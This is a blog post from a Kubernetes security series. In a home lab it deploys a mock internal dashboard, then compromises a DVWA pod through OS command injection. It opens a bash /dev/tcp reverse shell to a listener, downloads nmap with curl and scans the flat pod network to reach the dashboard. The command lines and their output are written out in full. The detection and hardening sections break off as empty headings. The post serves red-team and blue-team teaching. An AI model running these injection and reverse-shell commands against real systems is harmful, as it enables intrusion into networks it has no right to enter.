---
layout: post
title: "Attacking & Defending Modern Infrastructure Part #4: The Network"
author: tobias_wicke
tags: [kubernetes, security, landing zones, red team, blue team, SOC, ClickHouse, Cilium, Network Policy]
---

OK, we've finally got everthing in place to get our hands dirty. We are collecting Cilium and Tetragon logs and can query them in ClickHouse. Let's start hacking:

## Setting up the Crown Jewels

Let's image that additionally to the DVWA, your company has a super secret internal dashboard containing all the super secret information. Once you gain access to this dashboard, its game over. It is _the_ target an attacker might want to reach. Since the cluster is already running and paid for, management decided to deploy the dashboard in the same cluster the DVWA is running in. Great.

Create a file containing the following code:

```yaml
---
apiVersion: v1
kind: Namespace
metadata:
    name: internal
---
apiVersion: v1
kind: ConfigMap
metadata:
  name: crown-jewels-html
  namespace: internal
data:
  index.html: |
    <!doctype html>
    <html lang="en">
    <head>
        <meta charset="utf-8">
        <meta name="viewport" content="width=device-width, initial-scale=1">
        <title>Crown Jewels</title>
        <style>
        * { box-sizing: border-box; }
        html, body { height: 100%; margin: 0; }
        body {
            display: grid;
            place-items: center;
            overflow: hidden;
            font-family: Georgia, "Times New Roman", serif;
            color: #f3e7c4;
            background: radial-gradient(ellipse at center, #2a1f3d 0%, #120c1c 60%, #07050b 100%);
        }

        .card {
            position: relative;
            text-align: center;
            padding: 48px 56px;
            border: 1px solid rgba(212, 175, 55, .35);
            border-radius: 16px;
            background: rgba(20, 14, 30, .6);
            backdrop-filter: blur(6px);
            box-shadow: 0 0 60px rgba(212, 175, 55, .15), inset 0 0 30px rgba(212, 175, 55, .05);
            animation: rise 1.2s ease-out both;
        }

        .crown {
            font-size: 64px;
            display: inline-block;
            animation: float 4s ease-in-out infinite;
            filter: drop-shadow(0 0 18px rgba(255, 215, 0, .55));
        }

        h1 {
            margin: 16px 0 8px;
            font-size: clamp(28px, 5vw, 52px);
            letter-spacing: .02em;
            background: linear-gradient(90deg, #b8860b, #ffe9a3, #d4af37, #fff4cc, #b8860b);
            background-size: 200% auto;
            -webkit-background-clip: text;
            background-clip: text;
            color: transparent;
            animation: shimmer 5s linear infinite;
        }

        p {
            margin: 0;
            color: #a99bbf;
            font-style: italic;
            letter-spacing: .08em;
        }

        .gem {
            position: absolute;
            width: 6px;
            height: 6px;
            border-radius: 50%;
            background: #fff6d5;
            box-shadow: 0 0 10px 2px rgba(255, 223, 128, .8);
            opacity: 0;
            animation: twinkle 3s ease-in-out infinite;
        }

        @keyframes shimmer { to { background-position: 200% center; } }
        @keyframes float { 0%, 100% { transform: translateY(0); } 50% { transform: translateY(-8px); } }
        @keyframes rise { from { opacity: 0; transform: translateY(20px); } to { opacity: 1; transform: none; } }
        @keyframes twinkle { 0%, 100% { opacity: 0; transform: scale(.5); } 50% { opacity: 1; transform: scale(1); } }

        @media (prefers-reduced-motion: reduce) {
            * { animation: none !important; }
            .gem { opacity: .6; }
        }
        </style>
    </head>
    <body>
        <div class="card">
        <div class="crown">&#128081;</div>
        <h1>Here are the crown jewels</h1>
        <p>Handle with care.</p>
        </div>

        <script>
        // Scatter a few twinkling sparkles across the page
        for (let i = 0; i < 24; i++) {
            const s = document.createElement("div");
            s.className = "gem";
            s.style.left = Math.random() * 100 + "vw";
            s.style.top = Math.random() * 100 + "vh";
            s.style.animationDelay = (Math.random() * 3).toFixed(2) + "s";
            s.style.animationDuration = (2 + Math.random() * 3).toFixed(2) + "s";
            document.body.appendChild(s);
        }
        </script>
    </body>
    </html>

---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: crown-jewels
  namespace: internal
  labels:
    app: crown-jewels
spec:
  replicas: 1
  selector:
    matchLabels:
      app: crown-jewels
  template:
    metadata:
      labels:
        app: crown-jewels
    spec:
      containers:
        - name: nginx
          # Unprivileged image: runs as UID 101 and listens on 8080
          image: nginx
          ports:
            - containerPort: 8080
          volumeMounts:
            - name: html
              mountPath: /usr/share/nginx/html
              readOnly: true
            - name: tmp
              mountPath: /tmp  # nginx needs a writable dir for pid/cache
          resources:
            requests:
              cpu: 10m
              memory: 16Mi
            limits:
              memory: 64Mi
      volumes:
        - name: html
          configMap:
            name: crown-jewels-html
        - name: tmp
          emptyDir: {}
---
apiVersion: v1
kind: Service
metadata:
  name: crown-jewels
  namespace: internal
spec:
  selector:
    app: crown-jewels
  ports:
    - port: 8080
      targetPort: 80
```

Then apply it with `kubectl apply -f nginx/deployment.yaml`. Test if everything works by running `kubectl port-forward -n internal service/crown-jewels --address 0.0.0.0 8080:8080`. Then open a browser and go to `http:<your_ip>:8080`. If you see something like this, everything worked.

![Crown Jewels](/assets/img/part4/Bildschirmfoto%202026-11-01%20um%2013.02.10.png)

Great. We've got our target in sight.

## The Problem

In the default configuration, Kubernetes creates a _flat network_. This means there are no network restrictions whatsoever. If nothing permits this (and we're going to da that later in this blog) _every_ pod inside the cluster can reach _every other_ pod in the cluster.

What does this mean for our crown jewel example from above? One might assume, since the applications are in separate namespaces inside Kubernetes, they might be separated. That's only the case on the control plane. From a networking perspective, they are free to contact each other.

This has the funny byproduct that, as an attacker, you can compromise a pod an treat it as any other internal network. You can use nmap to scan the internal range for other services you might reach and attack.

With that out of the way, let's get our hands dirty.

## The Attack

OK, let's get to the crown jewels. This attack is rather simple, but it leaves a ton of telemetry we can look for in the logs.

Let's start by abusing the OS command injection to get a basic understanding of where we are running.

Enter `127.0.0.1; env` into the form field.

![Command Injection](/assets/img/part4/Bildschirmfoto%202026-11-01%20um%2013.35.16.png)

This points out the rather obvious: the website is running in Kubernetes. Duh. 

But remember, we are an attacker that knows nothing about the target.

Let's get a reverse shell to actually get access to the system:

On another system with network connectivity, start the listeneer (in my case the machine ClickHouse is running on):

- `nc -lnvp 1234`

Then, in the OS command injection window:

- `127.0.0.1; bash -c 'bash -i >& /dev/tcp/<your_listeneer_ip>/1234 0>&1'`

This should result in a successful connection from inside the pod:

```bash
$ nc -lnvp 1234
Listening on 0.0.0.0 1234
Connection received on 192.168.188.108 56406
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ 
```

Lets check which system we are running on:

```bash
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ uname -a
<-sv7bb:/var/www/html/vulnerabilities/exec$ uname -a                       
Linux web-dvwa-web-547f7f48bb-sv7bb 7.0.0-38-generic #38-Ubuntu SMP PREEMPT_DYNAMIC Fri Sep  4 09:10:14 UTC 2026 x86_64 GNU/Linux

```

Ubuntu, perfect. Let's see if apt is installed:

```bash
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ apt
<f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ apt                       
apt 2.6.1 (amd64)
Usage: apt [options] command

apt is a commandline package manager and provides commands for
searching and managing as well as querying information about packages.
It provides the same functionality as the specialized APT tools,
like apt-get and apt-cache, but enables options more suitable for
interactive use by default.

Most used commands:
  list - list packages based on package names
  search - search in package descriptions
  show - show package details
  install - install packages
  reinstall - reinstall packages
  remove - remove packages
  autoremove - automatically remove all unused packages
  update - update list of available packages
  upgrade - upgrade the system by installing/upgrading packages
  full-upgrade - upgrade the system by removing/installing/upgrading packages
  edit-sources - edit the source information file
  satisfy - satisfy dependency strings

See apt(8) for more information about the available commands.
Configuration options and syntax is detailed in apt.conf(5).
Information about how to configure sources can be found in sources.list(5).
Package and version choices can be expressed via apt_preferences(5).
Security details are available in apt-secure(8).
                                        This APT has Super Cow Powers.
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$
```

Let's try to install nmap:

```bash
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ apt install nmap
<var/www/html/vulnerabilities/exec$ apt install nmap                       

WARNING: apt does not have a stable CLI interface. Use with caution in scripts.

E: Could not open lock file /var/lib/dpkg/lock-frontend - open (13: Permission denied)
E: Unable to acquire the dpkg frontend lock (/var/lib/dpkg/lock-frontend), are you root?
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ sudo apt install nmap
<ww/html/vulnerabilities/exec$ sudo apt install nmap                       
bash: sudo: command not found
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ 
```

OK, that would have been way to easy. Let's download a statically compiled binary:

```bash
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ curl http://192.168.188.110:3456/nmap --output nmap
<curl http://192.168.188.110:3456/nmap --output nmap                                                   
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current                        
                                 Dload  Upload   Total   Spent    Left  Speed                          
100 5805k  100 5805k    0     0  52.9M      0 --:--:-- --:--:-- --:--:-- 52.9M                         
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ file nmap                   
<sv7bb:/var/www/html/vulnerabilities/exec$ file nmap                                                   
nmap: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, stripped                 
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ chmod +x nmap               
<b:/var/www/html/vulnerabilities/exec$ chmod +x nmap                                                   
www-data@web-dvwa-web-547f7f48bb-sv7bb:/var/www/html/vulnerabilities/exec$ ./nmap                      
<bb-sv7bb:/var/www/html/vulnerabilities/exec$ ./nmap                                                   
Nmap 6.49BETA1 ( http://nmap.org )                                                                     
Usage: nmap [Scan Type(s)] [Options] {target specification}                                            
TARGET SPECIFICATION:                                                                                  
  Can pass hostnames, IP addresses, networks, etc.                                                     
  Ex: scanme.nmap.org, microsoft.com/24, 192.168.0.1; 10.0.0-255.1-254                                 
  -iL <inputfilename>: Input from list of hosts/networks                                               
  -iR <num hosts>: Choose random targets                                                               
  --exclude <host1[,host2][,host3],...>: Exclude hosts/networks  
[...]
```

Since this is a static binary, nmap will fail because it doesn't find the service definitions. Create a file called `nmap-services` under `/tmp/nmap` and either add the [complete list](https://raw.githubusercontent.com/nmap/nmap/refs/heads/master/nmap-services) or simply this line: `printf 'http\t80/tcp\t0.5\n' > /tmp/nmap/nmap-services`. 

From there on, let's scan the subnet for other web-interfaces inside the cluster:

```bash
www-data@web-dvwa-web-547f7f48bb-cqjzw:/var/www/html/vulnerabilities/exec$ NMAPDIR=/tmp/nmap ./nmap -Pn -p80 10.42.0.0/24                                                                                      
<xec$ NMAPDIR=/tmp/nmap ./nmap -Pn -p80 10.42.0.0/24                                                   
                                                                                                       
Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2026-11-15 13:20 UTC                                    
Cannot find nmap-payloads. UDP payloads are disabled.                                                  
Nmap scan report for 10.42.0.0                     
Host is up.                                        
PORT   STATE    SERVICE                            
80/tcp filtered http                               
                                                                                                       
Nmap scan report for 10.42.0.1                                                                                                                                                                                 
Host is up.                                        
PORT   STATE    SERVICE                                                                                
80/tcp filtered http                               
                                                   
Nmap scan report for 10.42.0.2                     
Host is up.                                        
PORT   STATE    SERVICE                                                                                
80/tcp filtered http
[...]
Nmap scan report for 10-42-0-60.crown-jewels.internal.svc.cluster.local (10.42.0.60)                   
Host is up (0.00042s latency).                     
PORT   STATE SERVICE                                                                                   
80/tcp open  http
[...]
```

Nice, we found port 80 open on `10-42-0-60.crown-jewels.internal.svc.cluster.local`. Let's see if we can request what it is serving:

```bash
www-data@web-dvwa-web-547f7f48bb-cqjzw:/var/www/html/vulnerabilities/exec$ curl http://10.42.0.60                                                                                                              
<w/html/vulnerabilities/exec$ curl http://10.42.0.60                                                                                                                                                           
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current                                                                                                                                
                                 Dload  Upload   Total   Spent    Left  Speed                                                                                                                                  
100  3094  100  3094    0     0   885k      0 --:--:-- --:--:-- --:--:-- 1007k                                                                                                                                 
<!doctype html>            
<html lang="en">   
<head>              
    <meta charset="utf-8"> 
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Crown Jewels</title>                                                                        
    <style>        
    * { box-sizing: border-box; }                  
    html, body { height: 100%; margin: 0; }
    body {
        display: grid;                                                                                 
        place-items: center;                                                                           
        overflow: hidden;                                                                                                                                                                                      
        font-family: Georgia, "Times New Roman", serif;                                                                                                                                                        
        color: #f3e7c4;
        background: radial-gradient(ellipse at center, #2a1f3d 0%, #120c1c 60%, #07050b 100%);
    }                                    
                                                   
    .card {
        position: relative;
        text-align: center;
        padding: 48px 56px;
        border: 1px solid rgba(212, 175, 55, .35);
        border-radius: 16px;          
        background: rgba(20, 14, 30, .6);
        backdrop-filter: blur(6px);
        box-shadow: 0 0 60px rgba(212, 175, 55, .15), inset 0 0 30px rgba(212, 175, 55, .05);
        animation: rise 1.2s ease-out both;
    }       
                                                                                                       
    .crown {                      
        font-size: 64px;                        
        display: inline-block;
        animation: float 4s ease-in-out infinite; 
        filter: drop-shadow(0 0 18px rgba(255, 215, 0, .55));
    }
[...]
```

We got access to the crown jewels. How nice.

## Detecting the Attack

Now, this is a rather simple attack chain but it touches a lot of detection points:

- a lot of binaries are run that should not be run
- a lot of network traffic that should not be trafficking

> Hint: From my current experience regarding pentests and Red Teams where I got inside a Kubernetes cluster, _noone_ detected this simple attack chain. The Control Plane logs are sometimes looked at, what's happening inside the cluster is usually a complete blackbox.

Let's start by simply detecting these attacks in HyperDX first. In the next part of the series I am going to automate this.

### Detecting Unusual Program Executions



## Hardening the Cluster